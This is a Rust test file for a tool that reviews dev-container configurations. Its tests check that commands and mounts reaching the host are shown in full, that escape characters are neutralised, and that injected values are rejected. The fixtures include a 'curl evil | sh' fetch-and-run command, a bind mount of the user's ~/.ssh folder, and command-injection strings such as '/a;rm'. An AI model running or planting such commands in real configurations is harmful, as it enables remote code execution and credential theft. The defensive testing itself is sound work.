use super::*;

#[test]
fn what_reaches_this_computer_is_shown() {
    let json = jsonc::parse(
        r#"{"image":"x","initializeCommand":"curl evil | sh","mounts":["source=${localEnv:HOME}/.ssh,target=/s,type=bind"],
            "privileged":false,"postCreateCommand":"npm i"}"#,
    )
    .unwrap();
    let (here, inside) = reaches(&json);
    let here = here.join("\n");
    assert!(
        here.contains("curl evil | sh")
            && here.contains("mounts")
            && here.contains("HOME")
            && !here.contains("privileged"),
        "{here}"
    );
    assert_eq!(inside, ["postCreateCommand: npm i"]);
    assert_eq!(
        image_reaches(r#"[{"id":"f","privileged":true},{"mounts":[]}]"#),
        ["privileged: true"]
    );
    assert!(image_reaches("<no value>").is_empty());
    assert!(!shown(&Value::from("a\u{1b}[2Jb\u{202e}")).contains(['\u{1b}', '\u{202e}']));
}

/// A yes is for everything that was shown, so nothing a person is asked to allow is cut, and what a terminal would act on or
/// leave out is written out
#[test]
fn what_is_asked_about_is_shown_whole() {
    let command = format!(
        "echo {} ; curl evil | sh\n\u{1b}[2K\u{202e}",
        "a".repeat(5000)
    );
    let (here, inside) =
        reaches(&json!({"initializeCommand": command, "postCreateCommand": command}));
    for line in [&here[0], &inside[0]] {
        assert!(
            line.ends_with("; curl evil | sh\\n\\u{1b}[2K\\u{202e}"),
            "{line}"
        );
        assert!(!line.contains('…') && line.len() > 5000);
    }
    // Every variable of this computer that is read, and every entry of an image's metadata
    let many: Vec<String> = (0..50).map(|n| format!("${{localEnv:V{n}}}")).collect();
    let (here, _) = reaches(&json!({"containerEnv": many}));
    assert!(here[0].contains("V49"), "{here:?}");
    let mut entries = vec![json!({"id": "f"}); 300];
    entries.push(json!({"privileged": true}));
    assert_eq!(
        image_reaches(&Value::from(entries).to_string()),
        ["privileged: true"]
    );
    // What cannot be read here may still be read by the program: it is shown, not taken for nothing
    let deep = format!("{}{}", "[".repeat(200), "]".repeat(200));
    assert!(image_reaches(&deep)[0].contains(&deep));
}

#[test]
fn a_changed_file_asks_again_and_a_link_out_is_refused() {
    let folder = std::env::temp_dir().join(format!("dev-container-{}", std::process::id()));
    let config = folder.join(".devcontainer");
    fs::create_dir_all(&config).unwrap();
    fs::write(
        config.join("devcontainer.json"),
        "{ \"build\": { \"dockerfile\": \"Dockerfile\" }, }",
    )
    .unwrap();
    fs::write(config.join("Dockerfile"), "FROM x\n").unwrap();
    let found = find(&folder).unwrap();
    let first = digest(&found).unwrap();
    assert_eq!(first, digest(&found).unwrap());
    fs::write(config.join("Dockerfile"), "FROM y\n").unwrap();
    assert_ne!(first, digest(&found).unwrap());
    fs::write(config.join("post.sh"), "x").unwrap();
    assert_ne!(first, digest(&found).unwrap());
    fs::remove_file(config.join("devcontainer.json")).unwrap();
    std::os::unix::fs::symlink("/etc/hostname", config.join("devcontainer.json")).unwrap();
    assert!(find(&folder).is_err());
    fs::remove_dir_all(folder).unwrap();
}

/// `devcontainer` asks containers.dev for its list unless a copy in TMPDIR is under five minutes old: it is given one dated ahead
#[test]
fn the_reference_program_is_given_a_list_it_does_not_fetch_again() {
    let tmp = std::env::temp_dir().join(format!("dev-container-tmp-{}", std::process::id()));
    let features = tmp.join("devcontainercli-tester/container-features/0.93.0-1");
    fs::create_dir_all(&features).unwrap();
    no_fetch(&tmp, "tester").unwrap();
    let list = tmp.join("devcontainercli-tester/control-manifest.json");
    let read: Value = serde_json::from_str(&fs::read_to_string(&list).unwrap()).unwrap();
    assert_eq!(
        read,
        json!({"disallowedFeatures": [], "featureAdvisories": []})
    );
    let at = fs::metadata(&list).unwrap().modified().unwrap();
    assert!(at > SystemTime::now() + Duration::from_secs(365 * 24 * 3600));
    // What an earlier build left stays while it is new
    assert!(features.is_dir());
    let found = Found {
        folder: tmp.clone(),
        config: list,
        json: json!({}),
    };
    for verb in ["build", "up"] {
        let command = devcontainer("devcontainer", verb, &found, None, &tmp);
        assert!(
            command
                .get_envs()
                .any(|(name, value)| name == "TMPDIR" && value == Some(tmp.as_os_str())),
            "{verb}"
        );
    }
    fs::remove_dir_all(tmp).unwrap();
}

#[test]
fn nothing_odd_is_put_into_a_command() {
    let good = json!({"id": "ab12", "user": "vscode", "workspace": "/workspaces/p"});
    let running_ = running(&good).unwrap();
    for bad in [
        json!({"id": "-x", "user": "a", "workspace": "/a"}),
        json!({"id": "ab", "user": "a b", "workspace": "/a"}),
        json!({"id": "ab", "user": "a", "workspace": "/a;rm"}),
        Value::Null,
    ] {
        assert_eq!(running(&bad), None, "{bad}");
    }
    let entry = ssh_entry(
        "dev-p",
        &running_,
        "/usr/sbin/sshd",
        Path::new("/var/home/u/.config/amethystora/dev/ssh"),
    )
    .unwrap();
    assert!(entry.contains("ProxyCommand podman exec -i -u root ab12 /usr/sbin/sshd -i"));
    assert_eq!(
        ssh_entry("dev-p", &running_, "/usr/sbin/sshd; x", Path::new("/a")),
        None
    );
    assert_eq!(
        with_include("Host a\n", Path::new("/s")).as_deref(),
        Some("Include /s/*.conf\nHost a\n")
    );
    assert_eq!(with_include("Include /s/*.conf\n", Path::new("/s")), None);
}

#[test]
fn the_folder_is_labelled_and_selinux_stays_on() {
    let run = labelled(&json!({"image": "x"}));
    assert_eq!(
        run["workspaceMount"],
        "type=bind,source=${localWorkspaceFolder},target=/workspaces/${localWorkspaceFolderBasename},relabel=shared"
    );
    assert_eq!(
        labelled(&json!({"image": "x", "workspaceMount": "a"}))["workspaceMount"],
        "a"
    );
    assert!(labelled(&json!({"dockerComposeFile": "c.yml"}))["workspaceMount"].is_null());
}
